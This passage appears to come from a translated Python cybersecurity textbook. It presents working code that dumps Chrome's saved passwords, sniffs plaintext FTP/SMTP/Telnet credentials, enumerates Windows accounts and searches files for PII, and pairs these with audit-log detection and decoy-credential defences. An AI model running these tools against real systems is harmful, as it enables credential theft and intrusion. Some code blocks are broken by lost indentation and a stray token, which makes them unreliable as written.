加密密钥存储在 `C:\Users\<username>\AppData\Local\Google\Chrome\User Data\Local State`。该文件包含以 JSON 格式存储的 Base64 编码数据。在文件中搜索字符串 `os_crypt` 将得到类似以下内容：

```
"os_crypt":{"encrypted_key":"RFBBUEkBAAAA0Iyd3wEV0RGMegDAT8KX6wEAAAALQSdu/Ej6RK7YXNuB2Fp1AAAAAAIAAAAAABBmAAAAAQAAIAAAAJGQbFTfMvSUcBXz3PLtm8HlFeSEt2rRI64CNDwF4IhlAAAAAA6AAAAAAgAAIAAAADPBx4NlvAW3hdkKRF+JD8Qphvwxiy133A0hITOZZVrOMAAAAIDC9er80t1HcTs5ZamQEJIsqdDUNUx+K71TmHW+rV9lDMduEyEi0+CuMNFpYNVZ0EAAAABMPnYPGtM0J4Oncluna4/gbSMgZDkVc3pFBBMdCgh8pJTLguIjOHNG1GFWFreuzOYC/u5/Ez6GzCUoQilQWeMM"}
```

在这里，我们看到 JSON 文件中有一个 Base64 编码的数据块。以下代码片段从中提取主密钥：

```python
def getMasterKey(localState):
    with open(localState, "r") as f:
        state = json.loads(f.read())
    masterKey = base64.b64decode(state["os_crypt"]["encrypted_key"])[5:]
    masterKey = CryptUnprotectData(masterKey, None, None, None, 0)[1]
    return masterKey
```

使用 Python 的 `json` 和 `base64` 模块，代码获取这个 Base64 编码的数据块并进行解码。这会生成一个使用 Windows 内置加密模块创建的密文。

我们可以调用 Windows 数据保护 API（DPAPI）公开的 `CryptUnprotectData` 来解密这些数据并提取原始主密钥。由于用户账户已登录，操作系统可以访问用户的密码，这是解密数据所必需的。`getMasterKey` 函数返回用于加密密码数据的密钥。

#### 查询 Chrome 登录数据数据库

有了主密钥，就可以解密 Chrome 登录数据库中包含的密码了。默认用户数据库存储在 `C:\Users\<username>\AppData\Local\Google\Chrome\User Data\default\Login Data`。

如果 Chrome 正在运行，则无法访问此文件，因此代码使用 `shutil.copy2` 制作其本地副本。然后可以使用 Python 的 `sqlite3` 库进行查询。

在 Chrome 密码数据库中，我们需要名为 `logins` 的表。其中，`action_url`、`username_value` 和 `password_value` 列包含各种在线账户的 URL、用户名和密码。SQL 查询 `SELECT action_url, username_value, password_value FROM logins` 将获取这些结果，而调用 `cursor.fetchall` 将获取该调用返回的记录。

在这些结果中，URL 和用户名不被视为敏感信息，因此它们以未加密形式存储。另一方面，密码使用 AES 和从 Local State 文件中提取的主密钥进行加密。

#### 解析输出并解密密码

AES 加密算法是一种分组密码，这意味着它以固定大小的块来加密数据。因此，在使用 AES 设置加密时，需要一些数据：

- **密钥：** 用于加密/解密的密钥。在本例中，这是前面提取的主密钥。
- **操作模式：** 定义被加密/解密的不同块之间的关系。Chrome 使用伽罗瓦计数器模式（GCM）。
- **初始化向量（IV）：** 某些操作模式需要唯一的随机输入来进行第一次加密操作。这是一个公共值，与加密密码一起存储。

从数据库中提取的加密密码中，字节 3–14 是 IV，密文从字节 15 开始。`Cryptodome` 包有一个 `AES` 模块，允许我们创建 AES 解密器实例（传入加密密钥、操作模式和 IV）并解密密码。`decryptPassword` 函数对每个密码执行此操作，并在返回结果之前去除填充。

### 运行代码


 
如果你的系统上安装了 Google Chrome 并且其中存储了密码，那么这个程序可以提取它们。如果没有，请尝试安装 Chrome 并在运行代码之前创建一两个假密码（通过登录页面并保存凭据）。这样做之后，你应该会得到类似下面的结果：

> `python ChromeDump.py`
>
> `http://example.com/`
>
> Username: `user`
>
> Password: `Password!123`

![Image 32](img/index-132_1.png)

**110**

**第 7 章** ■ **访问凭据**

如图所示，Chrome 已缓存了为 `http://example.com` 网站存储的用户名/密码组合 `user` 和 `Password!123`。这些凭据可用于访问在线账户以获取更多敏感数据，或推进攻击者的目标。

### 监控 Chrome 密码

上一节的代码示例通过从文件中提取凭据并使用 Windows 内置功能解密数据来访问用户凭据。

这使得这种攻击难以检测，因为很少有可供查找的入侵指标。

任何尝试解密 Google Chrome 缓存密码的行为都需要访问存储在 Login Data 文件中的主密钥。使用 Python，我们可以监控对这些文件的访问请求，从而识别可能表明攻击的异常请求。

#### 启用文件审核

Windows 操作系统允许文件审核，但默认情况下未启用。要为 Local State 文件启用文件审核，请在 Windows 资源管理器中导航到该文件，右键单击并选择属性。这将打开一个类似于图 7.2 的对话框。

**图 7.2：** Local State 属性对话框

![Image 33](img/index-133_1.png)

![Image 34](img/index-133_2.png)

**第 7 章** ■ **访问凭据 111**

图 7.2 显示了打开到安全选项卡的属性对话框。在此窗口中，单击高级按钮以打开高级安全设置对话框，如图 7.3 所示。

**图 7.3：** 高级安全设置对话框

如图 7.3 所示，在审核选项卡上进行更改需要管理员权限。单击继续按钮后，可以添加审核条目。图 7.4 显示了一个示例条目，允许任何人对此文件具有读取和执行访问权限以进行审核日志记录。

单击应用和确定关闭这些窗口后，Local State 文件的审核功能即已启用。将来尝试访问它的行为将被记录在 Windows 事件日志中。

#### 检测 Local State 访问尝试

为 Chrome 的 Local State 文件启用文件审核后，我们可以监控对它的访问尝试。这使得检测是否有人可能试图提取 Chrome 缓存的凭据成为可能。

![Image 35](img/index-134_1.png)

![Image 36](img/index-134_2.png)

**112**

**第 7 章** ■ **访问凭据**

**图 7.4：** 示例文件审核条目

**DetectLocalStateAccess.py**

```
import win32evtlog

server = "localhost"

logtype = "Security"

flags = win32evtlog.EVENTLOG_FORWARDS_READ|\
win32evtlog.EVENTLOG_SEQUENTIAL_READ

def QueryEventLog(eventID, filename=None):
    logs = []
    if not filename:
        h = win32evtlog.OpenEventLog(server,logtype)
    else:
        h = win32evtlog.OpenBackupEventLog(server,filename)
    while True:
        events = win32evtlog.ReadEventLog(h,flags,0)
        if events:
            for event in events:
                if event.EventID == eventID:
                    logs.append(event)
        else:
            break
    return logs

def DetectLocalStateAccess():
    events = QueryEventLog(4663)
    for event in events:
```

![Image 37](img/index-135_1.png)

![Image 38](img/index-135_2.png)

**第 7 章** ■ **访问凭据 113**

```
        if event.StringInserts[6].endswith("Local State"):
            print("%s (PID %s) accessed Local State at %s" %
            (event.StringInserts[11],event.StringInserts[10],event.TimeGenerated))

DetectLocalStateAccess()
```

代码示例 `DetectLocalStateAccess.py` 实现了这一目标。它使用前几章中展示的 `QueryEventLog` 函数从 Windows 日志中提取具有特定事件 ID 的日志条目。该代码需要在本地安全策略中启用审核对象访问。

在这种情况下，感兴趣的事件 ID 是 `4663`。图 7.5 显示了一个示例事件记录。

**图 7.5：** 示例审核事件

识别具有此事件 ID 的日志后，程序通过检查 `StringInserts[6]` 的值（即图 7.5 中的 `ObjectName` 属性）来测试它们是否针对名为 Local State 的文件。如果是，程序将打印一条消息，说明某个进程在特定时间尝试访问此文件。

### 运行代码

由于在上一节运行 `ChromeDump` 之后才为 Local State 激活了审核，因此不应存在任何事件。运行 `ChromeDump` 以创建恶意访问的事件日志条目。

**114**

**第 7 章** ■ **访问凭据**

访问 Windows 事件日志需要管理员级别权限。在管理员命令提示符中运行 `python DetectLocalStateAccess.py` 以产生类似于以下的结果：

> `python DetectLocalStateAccess.py`
>
> `C:\Users\hepos\AppData\Local\Programs\Python\Python39\python.exe` (PID `0x493c`) accessed Local State at `2021-08-15 14:20:38`
>
> `C:\Users\hepos\AppData\Local\Programs\Python\Python39\python.exe` (PID `0x493c`) accessed Local State at `2021-08-15 14:20:38`

如图所示，我们获得了访问的可执行文件名称、进程 ID 和时间戳。如果访问尝试是由 Chrome 或 Windows 进程以外的进程进行的，则 Chrome 浏览器密码缓存中存储的凭据可能已泄露。

## 网络嗅探

从 Web 浏览器转储用户凭据需要访问目标系统。

然而，在某些情况下，访问目标无线网络可能足以获取用户名和密码。

大多数现代网络协议使用传输层安全（TLS）来加密传输中的数据。但是，一些安全性较弱的系统，如物联网（IoT）设备，可能使用 Telnet 等不安全的协议。如果是这种情况，凭据可能在网络流量中可见。

### 使用 scapy 嗅探密码

在 Python 中，`scapy` 是网络流量分析的首选模块。使用 `scapy`，不仅可以构建和发送数据包，还可以嗅探网络上流动的流量并对其进行分析。

**NetworkCredentialSniffing.py**

```
from scapy.all import *
from base64 import b64decode
import re

def ExtractFTP(packet):
    payload = packet[Raw].load.decode("utf-8").rstrip()
    if payload[:4] == 'USER':
        print("%s FTP Username: %s" % (packet[IP].dst,payload[5:]))
    elif payload[:4] == 'PASS':
        print("%s FTP Password: %s" % (packet[IP].dst,payload[5:]))

emailregex = '^[a-z0-9]+[\._]?[a-z0-9]+[@]\w+[.]\w{2,3}$'
unmatched = []

def ExtractSMTP(packet):
    payload = packet[Raw].load
    try:
        decoded = b64decode(payload)
        decoded = decoded.decode("utf-8")
        connData = [packet[IP].src,packet[TCP].sport]
        if re.search(emailregex,decoded):
            print("%s SMTP Username: %s" % (packet[IP].dst,decoded))
            unmatched.append([packet[IP].src,packet[TCP].sport])
        elif connData in unmatched:
            print("%s SMTP Password: %s" % (packet[IP].dst,decoded))
            unmatched.remove(connData)
    except:
        return

awaitingLogin = []
awaitingPassword = []

def ExtractTelnet(packet):
    try:
        payload = packet[Raw].load.decode("utf-8").rstrip()
    except:
        return
    if packet[TCP].sport == 23:
        connData = [packet[IP].src,packet[TCP].sport] # Server is source
        if payload[:5] == "login":
            awaitingLogin.append(connData)
            return
        elif payload[:8] == "Password":
            awaitingPassword.append(connData)
            return
    else:
        connData = [packet[IP].dst,packet[TCP].dport] # Client is source
        if connData in awaitingLogin:
            print("%s Telnet Username: %s" % (packet[IP].dst,payload))
            awaitingLogin.remove(connData)
        elif connData in awaitingPassword:
            print("%s Telnet Password: %s" % (packet[IP].dst,payload))
            awaitingPassword.remove(connData)

packets = rdpcap("merged.pcap")
for packet in packets:
```


 
 ```
if packet.haslayer(TCP) and packet.haslayer(Raw):

if packet[TCP].dport == 21:

ExtractFTP(packet)

elif packet[TCP].dport == 25:

ExtractSMTP(packet)

elif packet[TCP].sport == 23 or packet[TCP].dport == 23:

ExtractTelnet(packet)
```

![Image 39](img/index-138_1.png)

**116**

## 第 7 章 ■ 获取凭据

代码示例 `NetworkCredentialSniffing.py` 使用 `scapy` 监控网络流量中的用户凭据。该程序专注于三种协议，如果这些协议未受 TLS 保护，则会以明文形式发送其凭据。

#### 基于端口的协议识别

`NetworkCredentialSniffing` 旨在从三种类型的网络流量中提取凭据。为此，它需要将特定的数据包发送到正确的分析函数。

最简单的方法是假设所讨论的协议将使用标准端口。在验证数据包具有 TCP 层并携带有效载荷后，代码假设端口 21、25 和 23 分别与 FTP、SMTP 和 Telnet 流量相关联。

#### 嗅探 FTP 密码

文件传输协议（FTP）是最简单的分析协议。原因在于 FTP 流量的结构使得用户在每个数据包中发送命令和一些数据。图 7.6 显示了一个示例 FTP 数据包。

**图 7.6：** Wireshark 中的示例 FTP 数据包

在图 7.6 中，客户端正在向服务器发送用户名。这包括一个包含 `USER` 命令后跟用户名的数据包。类似地，发送密码的数据包将使用 `PASS` 命令后跟密码。

**第 7 章 ■ 获取凭据 117**

以下代码片段展示了如何从网络流量中提取这些凭据：

```
def ExtractFTP(packet):
    payload = packet[Raw].load.decode("utf-8").rstrip()
    if payload[:4] == 'USER':
        print("%s FTP Username: %s" % (packet[IP].dst,payload[5:]))
    elif payload[:4] == 'PASS':
        print("%s FTP Password: %s" % (packet[IP].dst,payload[5:]))
```

在 `scapy` 中，数据包携带的数据或其*有效载荷*存储在 `Raw` 层的 `load` 字段中。此代码提取有效载荷，将其解码为字符串，并去除不必要的空白。然后，如果数据以 `USER` 或 `PASS` 开头，则提取用户名或密码并将其打印到终端。

#### 提取 SMTP 密码

FTP 的结构使其易于识别和提取其流量中的凭据。SMTP 缺乏相同的结构，这使得这项工作更加困难。图 7.7 显示了一个示例 SMTP 会话。

在图 7.7 中，我们可以看到正在撰写的消息，但看不到认证过程。这是因为 SMTP 使用 Base64 编码来混淆登录信息。以 `334` 开头的两行来自服务器，提示输入用户名和密码，其后的行是客户端包含请求信息的响应。

以下代码片段利用这种 Base64 编码的使用来识别 SMTP 会话中的潜在用户凭据：

```
emailregex = '^[a-z0-9]+[\._]?[a-z0-9]+[@]\w+[.]\w{2,3}$'
unmatched = []

def ExtractSMTP(packet):
    payload = packet[Raw].load
    try:
        decoded = b64decode(payload)
        decoded = decoded.decode("utf-8")
        connData = [packet[IP].src,packet[TCP].sport]
        if re.search(emailregex,decoded):
            print("%s SMTP Username: %s" % (packet[IP].dst,decoded))
            unmatched.append([packet[IP].src,packet[TCP].sport])
        elif connData in unmatched:
            print("%s SMTP Password: %s" % (packet[IP].dst,decoded))
            unmatched.remove(connData)
    except:
        return
```

![Image 40](img/index-140_1.png)

![Image 41](img/index-140_2.png)

**118**

## 第 7 章 ■ 获取凭据

**图 7.7：** Wireshark 中的示例 SMTP 会话

`ExtractSMTP` 函数中包含一个 `try-except` 结构。这尝试运行 `try` 块中的代码，然后在 `except` 块中捕获任何异常。

在这种情况下，使用 `try-except` 旨在识别可能是 Base64 编码的数据。`try` 块中对 `b64decode` 的调用将在数据无法干净解码时抛出异常。这意味着任何进入下一行代码的数据理论上都是 Base64 编码的，就像 SMTP 会话中的登录信息一样。

由于 SMTP 中的用户名通常是电子邮件地址，我们可以测试解码数据中是否识别出了用户名。代码片段顶部的 `emailregex` 变量旨在匹配电子邮件地址。如果 `re.search` 返回与此正则表达式的匹配，则解码数据被解释为用户名并如此报告。此外，连接被记录为在 `unmatched` 变量中等待密码。

![Image 42](img/index-141_1.png)

![Image 43](img/index-141_2.png)

**第 7 章 ■ 获取凭据 119**

如果正则表达式不匹配，则代码测试连接是否正在等待密码。由于这应该紧跟在用户名之后，因此在等待密码的连接中出现的 Base64 数据片段很可能是密码。

此测试有助于区分密码与 SMTP 会话中可能注册为误报的其他 Base64 编码数据。

#### 跟踪 Telnet 认证状态

SMTP 嗅探代码执行了一些状态跟踪以帮助区分密码与其他 Base64 编码数据，但它在尝试识别凭据时可以利用凭据是 Base64 编码的这一事实。在 Telnet 中，情况并非如此，因此需要更多的状态跟踪。

图 7.8 显示了一个示例 Telnet 会话。

**图 7.8：** Wireshark 中的示例 Telnet 会话

**120**

## 第 7 章 ■ 获取凭据

在此图中，用户名和密码由服务器用包含 `login` 和 `Password` 字样的数据包提示。这些提示特定于 Telnet 实现，但以下代码示例使用它们来识别 Telnet 流量中的凭据：

```
awaitingLogin = []
awaitingPassword = []

def ExtractTelnet(packet):
    try:
        payload = packet[Raw].load.decode("utf-8").rstrip()
    except:
        return
    if packet[TCP].sport == 23:
        connData = [packet[IP].src,packet[TCP].sport] # Server is source
        if payload[:5] == "login":
            awaitingLogin.append(connData)
            return
        elif payload[:8] == "Password":
            awaitingPassword.append(connData)
            return
    else:
        connData = [packet[IP].dst,packet[TCP].dport] # Client is source
        if connData in awaitingLogin:
            print("%s Telnet Username: %s" % (packet[IP].dst,payload))
            awaitingLogin.remove(connData)
        elif connData in awaitingPassword:
            print("%s Telnet Password: %s" % (packet[IP].dst,payload))
            awaitingPassword.remove(connData)
```

在过滤要发送进行分析的数据包时，只有 `ExtractTelnet` 函数接收双向流动的数据包。原因是监控服务器的消息以获取提示，并监控客户端的消息以获取响应。

外部 `if` 语句的 `if` 块旨在分析来自服务器的数据包。如果数据包包含 `Login:` 提示，则有关连接的信息（包括客户端 IP 和端口号）被添加到跟踪等待用户名的连接的数组中。如果数据包包含 `Password:` 提示，则连接数据被添加到 `awaitingPassword` 数组。

来自客户端的数据包在外部 `if` 语句的 `else` 块中进行分析。如果数据包属于等待登录的连接，则数据包的内容被记录为用户名。如果它正在等待密码，则内容被打印为密码。否则，数据包被忽略，因为它包含的是除凭据之外的数据。

**第 7 章 ■ 获取凭据 121**

### 运行代码

目前，该代码旨在读取和处理名为 `merged.pcap` 的网络流量捕获文件的内容，该文件包含一个 FTP、SMTP 和 Telnet 会话。将 Python 和 pcap 文件放在同一文件夹中，运行代码以产生以下结果：

```
>python NetworkCredentialSniffing.py

192.168.0.1 Telnet Username: fake
```


 
 192.168.0.1 Telnet 密码: user

192.168.1.231 FTP 用户名: ftp

192.168.1.231 FTP 密码: ftp

74.53.140.153 SMTP 用户名: gurpartap@patriots.in

74.53.140.153 SMTP 密码: punjab@123

如所示，代码识别了每个会话的用户名和密码。然后，这些凭据可用于访问这些服务，以及目标环境中其他系统上的潜在用户账户。

### 创建欺骗性网络连接

上一节中展示的代码样本对防御者和攻击者具有同等价值。识别凭据是否以明文形式暴露在网络流量中的能力，使得在造成进一步损害之前更改这些凭据成为可能。

防御者还可以利用攻击者从网络流量中嗅探凭据的行为进行主动防御。通过创建指向蜜罐服务或账户的虚假流量，防御者可以诱骗攻击者暴露其存在，或浪费攻击者的时间使其使用这些虚假凭据。

#### DecoyCredentials.py

```python
import ftplib, telnetlib

from time import sleep

def FTPConnection(ip,username,password):

ftp = ftplib.FTP(host=ip,user=username,passwd=password)

sleep(5)

ftp.quit()

def TelnetConnection(ip,username,password):

telnet = telnetlib.Telnet(ip)

telnet.read_until(b"login: ")

telnet.write(bytes(username+"\n","utf-
8"))
```

*续*

```python
telnet.read_until(b"Password: ")

telnet.write(bytes(password+"\n","utf-
8"))

telnet.read_all()

sleep(1)

telnet.write(b"exit\n")

ip = "3.20.135.129"

username = "fake"

password = "fake"

TelnetConnection(ip,username,password)
```

在这些协议中，FTP 和 Telnet 是在家中最容易设置的。代码样本 `DecoyCredentials.py` 使用虚假凭据创建与 FTP 和 Telnet 服务器的连接。

#### 创建诱饵连接

如上一节所示，使用 `ftplib` 库在 Python 中设置 FTP 客户端很容易。调用 `FTP` 构造函数并传入目标 IP 地址、用户名和密码即可创建连接。短暂休眠后，我们调用 `quit()` 关闭连接。

对于 Telnet，则稍微困难一些。调用 `Telnet` 构造函数仅创建底层连接。我们需要确定何时发送用户名和密码，并在正确的时间执行。

`telnetlib` 中的 `read_until` 函数使这成为可能。通过监视本章前面"跟踪 Telnet 认证状态"部分讨论的相同提示（`login` 和 `Password`），我们可以用虚假用户名和密码进行响应。认证完成后，我们读取服务器发送的数据（横幅消息），休眠，然后终止连接。

### 运行代码

测试此代码需要访问 FTP 和 Telnet 服务器。在 Ubuntu 上，可以使用以下命令进行设置：

```
sudo apt-get install telnet vsftpd
sudo service inetd start
sudo service vsftpd start
```

启动服务后，修改代码以指向正确的 IP 地址。然后，尝试在调用 `FTPConnection` 或 `TelnetConnection` 的主函数中运行代码。

代码产生的输出取决于服务器配置。如果目标账户不存在，代码将产生错误。如果存在，则应建立连接并干净地终止。

在 Wireshark 中，我们可以看到尝试登录产生的流量。图 7.9 展示了一个示例 FTP 连接。

**图 7.9：** 使用虚假凭据的 FTP 连接

在图 7.9 中，我们可以清楚地看到发送到服务器的用户名和密码。这些数据将被 `NetworkCredentialSniffing.py` 收集，并被错误地解释为有效的账户凭据。

## 总结

在本章中，我们探讨了如何使用 Python 代码从各种来源提取用户凭据。第一组代码样本研究了如何从 Google Chrome 中导出凭据，以及如何使用文件审计来检测此类尝试。

第二个示例侧重于网络层。攻击代码展示了不安全的协议如何泄露凭据，这些凭据可以使用 `scapy` 收集。

这一事实也可以被防御者利用，他们使用这些协议故意植入虚假凭据，让攻击者看到，并将攻击者引导至蜜罐。

## 建议练习

1. FTP、SMTP 和 Telnet 只是以明文传递凭据的部分网络协议。修改 `NetworkCredentialSniffing.py` 以包含 POP3 和其他协议。

2. 目前，`DecoyCredentials.py` 在启动和终止会话之间进行休眠。添加异常处理（针对无效账户）和代码，使代码在目标系统上执行某些操作。

---

# 第 8 章

## 执行发现

MITRE ATT&CK 框架的 Pre-ATT&CK 战术讨论了如何收集有关目标环境的信息以准备攻击。然而，从目标网络外部可获得的信息可能是有限的。

MITRE ATT&CK 的"发现"战术讨论了从目标环境内部收集信息的方法。此战术包含 27 种技术，如图 8.1 所示。

**图 8.1：** MITRE ATT&CK：发现

在本章中，我们将重点收集有关目标计算机上的用户账户和文件的信息。本章的第一部分讨论如何通过 MITRE ATT&CK 的账户发现技术收集有关用户账户的情报，以及如何检测此类收集。第二部分探讨如何作为文件和目录发现技术的一部分识别文件中的有价值数据，以及如何检测此类数据收集。

本章的代码样本存档可在 https://www.wiley.com/go/pythonforcybersecurity 找到，包含以下样本代码文件：

- `UserDiscovery.py`
- `LastLogin.py`
- `DetectAdminLogin.py`
- `FileDiscovery.py`
- `MonitorDecoyContent.py`
- `CreateDecoyContent.py`

## 账户发现

访问用户账户对于攻击者扩展其对目标环境的访问权限和实现其总体目标至关重要。为了获得对这些用户账户的访问权限，攻击者首先需要发现它们的存在，并收集足够的信息以对其发起智能攻击。

### 收集用户账户数据

在 Windows 或 *nix 系统上，用户账户数据不被视为敏感数据。任何用户账户都可以收集系统上所有账户的高级信息，这使得攻击者可以轻松收集有价值的数据。

#### UserDiscovery.py

```python
import os,wmi

w = wmi.WMI()

# Get list of Administrator Accounts
admins = None
for group in w.Win32_Group():
    if group.Name == "Administrators":
        users = group.associators(wmi_result_class="Win32_UserAccount")
        admins = [a.Name for a in users]

# List user accounts on device
for user in w.Win32_UserAccount():
    print("Username: %s" % user.Name)
    print("Administrator: %s" % (user.Name in admins))
    print("Disabled: %s" % user.Disabled)
    print("Domain: %s" % user.Domain)
    print("Local: %s" % user.LocalAccount)
    print("Password Changeable: %s"%user.PasswordChangeable)
    print("Password Expires: %s" % user.PasswordExpires)
    print("Password Required: %s" % user.PasswordRequired)
    print("\n")

# Print Windows Password Policy
print("Password Policy:")
print(os.system("net accounts"))
```


 
代码示例 `UserDiscovery.py` 从受攻陷的系统中收集几种不同类型的账户数据。它利用一些 Windows 内置工具，为每个用户账户构建高级配置文件，并收集有关系统密码策略的信息。

#### 识别管理员账户

Windows 使用组的概念来管理操作系统内的访问权限和权限。可以使用以下 Python 代码访问 Windows 计算机上的组列表：

```
import wmiw = wmi.WMI()

for group in w.Win32_Group():

print(group.Name)
```

运行此代码应产生类似于以下的结果：

```
Administrators
Device Owners
Distributed COM Users
Event Log Readers
Guests
Hyper-V Administrators
IIS_IUSRS
Performance Log Users
Performance Monitor Users
Remote Management Users
System Managed Accounts Group
Users
```

请注意，`Administrators` 是列出的组之一。`UserDiscovery` 利用这一事实来获取本地系统上管理员账户的列表。在识别 `Administrators` 组后，调用 `group.associators(wmi_result_class="Win32_UserAccount")` 即可获取具有管理员级别访问权限的用户账户列表。

然后，代码收集这些用户的名称，以便与其他账户信息结合，如下一节所示。

#### 收集用户账户信息

前面的示例使用 `wmi` 模块的 `Win32_Group` 函数来列出组名。存在一个类似的函数（`Win32_UserAccount`）用于列出系统上的用户账户。在 PowerShell 中，等效代码是 `Get-WmiObject Win32_UserAccount | Select-Object *`。

遍历用户账户列表可为每个账户提供多个属性，包括以下内容：

- `AccountType`
- `Caption`
- `Description`
- `Disabled`
- `Domain`
- `FullName`
- `InstallDate`
- `LocalAccount`
- `Lockout`
- `Name`
- `PasswordChangeable`
- `PasswordExpires`
- `PasswordRequired`
- `SID`
- `SIDType`
- `Status`

代码会打印其中几个属性的值，以及该账户是否具有管理员权限（基于本章前一部分检索到的信息）。

#### 访问 Windows 密码策略

密码策略可以为攻击者提供宝贵的信息。例如，知道最小密码长度为八个字符可以大大加快密码破解速度，因为无需测试更短的密码选项，而且大多数用户的密码将恰好为八个字符。

在 Windows 上，有关密码策略的信息可通过 `net accounts` 命令获取。代码使用 `os.system` 运行此命令，并将结果打印到终端。

### 运行代码

运行代码以产生类似于以下的结果。为简洁起见，输出被截断。

```
>python UserDiscovery.py
Username: Administrator
Administrator: True
Disabled: True
Domain: DESKTOP-R40BBJ1
Local: True
Password Changeable: True
Password Expires: False
Password Required: True
Username: DefaultAccount
Administrator: False
Disabled: True
Domain: DESKTOP-R40BBJ1
Local: True
Password Changeable: True
Password Expires: False
Password Required: False
...
Password Policy:
Force user logoff how long after time expires?: Never
Minimum password age (days): 0
Maximum password age (days): 42
Minimum password length: 0
Length of password history maintained: None
Lockout threshold: Never
Lockout duration (minutes): 30
Lockout observation window (minutes): 30
Computer role: WORKSTATION
The command completed successfully.
0
```

这些结果可以识别哪些账户处于活动状态，以及它们是域账户还是本地账户。这两个事实在选择用于密码猜测攻击的目标账户时都很有用。

此外，有关计算机密码策略的信息可以帮助指导密码猜测攻击。例如，如果密码在一定天数后强制重置，这可能意味着暴力密码猜测攻击不可行，因为它无法及时完成。

### 监控用户账户

上一节演示的技术都利用了合法的 Windows 功能。这使得这些技术难以检测或阻止。对于用户账户监控，更好的方法是寻找攻击者利用其收集的信息的实例。

#### 监控最后登录时间

诱饵账户是检测入侵的有用工具，因为不存在用户访问它们的合法理由。如果对诱饵账户进行了访问尝试，那么它自动就是可疑的。

**LastLogin.py**

```
from subprocess import check_output
import re

def checkLastLogin(user):
    res = check_output("net user "+user)
    logon = re.findall("Last logon\s*([^\r\n]+)",res.decode("utf-8"))[0]
    if logon != "Never":
        print("%s last logged in %s" % (user,logon))

decoyAccounts = ["tester","testuser"]

for user in decoyAccounts:
    checkLastLogin(user)
```

代码示例 `LastLogin.py` 使用 `subprocess` 模块运行 Windows 的 `net user` 命令。此命令的输出中包含给定账户的最后一次成功登录。

使用正则表达式，我们可以解析出这个 `Last logon` 字段。使用的正则表达式是 `Last logon\s*([^\r\n]+)`。它查找字符串 `Last logon`，后跟空白字符（`\s*`），最后是除换行符以外的任何内容。这最后一部分包含上次登录的时间，并被捕获到 `logon` 变量中。

从未被访问过的账户的最后登录时间将为 `Never`。如果某个诱饵账户不是这种情况，则打印该账户的最后登录时间。

#### 监控管理员登录尝试

`UserDiscovery` 收集的账户属性之一是账户是否属于 `Administrators` 组。这很有趣，因为管理员在系统上拥有广泛的访问权限。

具有特殊权限的账户登录由 Windows 事件 `4672` 跟踪。图 8.2 显示了此事件的示例。

**图 8.2：** 特殊登录事件示例

如图所示，此事件包括账户的用户名、域和权限。这些事件对管理员账户和 SYSTEM 账户都会触发。

**DetectAdminLogin.py**

```
import win32evtlog

server = "localhost"
logtype = "Security"
flags = win32evtlog.EVENTLOG_FORWARDS_READ|\
        win32evtlog.EVENTLOG_SEQUENTIAL_READ

def QueryEventLog(eventID, filename=None):
    logs = []
    if not filename:
        h = win32evtlog.OpenEventLog(server,logtype)
    else:
        h = win32evtlog.OpenBackupEventLog(server,filename)
    while True:
        events = win32evtlog.ReadEventLog(h,flags,0)
        if events:
            for event in events:
                if event.EventID == eventID:
                    logs.append(event)
        else:
            break
    return logs

def DetectAdministratorLogin():
    events = QueryEventLog(4672)
    for event in events:
        if event.StringInserts[0].startswith("S-1-5-21"):
            print("Login attempt by %s at %s" % 
                  (event.StringInserts[1],event.TimeGenerated))

DetectAdministratorLogin()
```

所示的代码示例 `DetectAdminLogin` 使用 Python 的 `win32evtlog` 模块提取特殊账户登录的记录。`DetectAdministratorLogin` 函数遍历这些事件，并识别 SID 以 `S-1-5-21` 开头的事件，这表示用户账户。

### 运行代码

修改 `LastLogin.py` 中的 `decoyAccounts` 变量，使其包含系统上存在的账户名称。运行代码应产生类似于以下的输出：

```
>python LastLogin.py
testuser last logged in 7/31/2021 3:06:42 PM
```


 
此输出显示了 `testuser` 账户的最后登录时间，但没有显示 `tester` 账户的。这是因为 `tester` 是一个已创建但从未访问过的账户，与 `testuser` 不同。其缺少最后登录时间表明它未被未授权用户访问过。

## 第 8 章 ■ 执行发现 133

现在，在管理员命令提示符中运行 `DetectAdminLogin.py`。如果你最近使用管理员账户登录过，应该会看到类似以下的输出：

```
>python DetectAdminLogin.py

Login attempt by <username> at 2021-
08-
31 22:13:41

Login attempt by <username> at 2021-
08-
31 22:13:41
```

这些结果表明，具有特殊权限的用户最近登录了该计算机。根据最小权限原则，提升的权限应仅在必要时授予或使用，因此此访问尝试可能值得进一步调查。

需要注意的是，Windows 仅短期存储此日志信息（通常不到一天）。应定期收集和处理日志及警报，以确保重要事件不会被遗漏。

## 文件和目录发现

现代企业在计算机上运行，这意味着普通系统可以保存大量敏感且有价值的数​​据。数据的数量和价值可能因系统而异，但每台计算机都有攻击者感兴趣的内容。

识别到系统上敏感信息的攻击者可能会窃取它以转售，或者使用勒索软件对其进行加密。或者，在系统上发现的数据可能对横向移动或制作鱼叉式网络钓鱼活动有价值。

然而，在攻击者可以使用这些数据之前，他们需要先找到它。

### 识别有价值的文件和文件夹

许多人在自己的计算机上查找文件时都会遇到困难，因此攻击者在识别他人系统上感兴趣的文件时可能会更加困难。然而，Python 有一些内置功能可以提高文件发现的便捷性和效率。

**FileDiscovery.py**

```
import os,re

from zipfile import ZipFile

email_regex = '[a-z0-9]+[\._]?[a-z0-9]+[@]\w+[.]\w{2,3}'
phone_regex = '[(]?[0-9]{3}[)]?-[0-9]{3}-[0-9]{4}'
ssn_regex = '[0-9]{3}-[0-9]{2}-[0-9]{4}'

regexes = [email_regex, phone_regex, ssn_regex]

def findPII(data):
    matches = []
    for regex in regexes:
        m = re.findall(regex,data)
        matches += m
    return matches

def printMatches(filedir,matches):
    if len(matches) > 0:
        print(filedir)
        for match in matches:
            print(match)

def parseDocx(root,docs):
    for doc in docs:
        matches = None
        filedir = os.path.join(root,doc)
        with ZipFile(filedir,"r") as zip:
            data = zip.read("word/document.xml")
            matches = findPII(data.decode("utf-8"))
            printMatches(filedir,matches)

def parseText(root,txts):
    for txt in txts:
        filedir = os.path.join(root,txt)
        with open(filedir,"r") as f:
            data = f.read()
            matches = findPII(data)
            printMatches(filedir,matches)

txt_ext = [".txt",".py",".csv"]

def findFiles(directory):
    for root,dirs,files in os.walk(directory):
        parseDocx(root,[f for f in files if f.endswith(".docx") mas])
        for ext in txt_ext:
            parseText(root,[f for f in files if f.endswith(ext)])

directory = os.path.join(os.getcwd(),"Documents")
findFiles(directory)
```

代码示例 `FileDiscovery.py` 搜索目录树以查找包含潜在有价值数据的文件。如果发现此数据，它会将其以及包含该数据的文件名提供给攻击者。

**第 8 章** ■ **执行发现 135**

### 用于数据发现的正则表达式

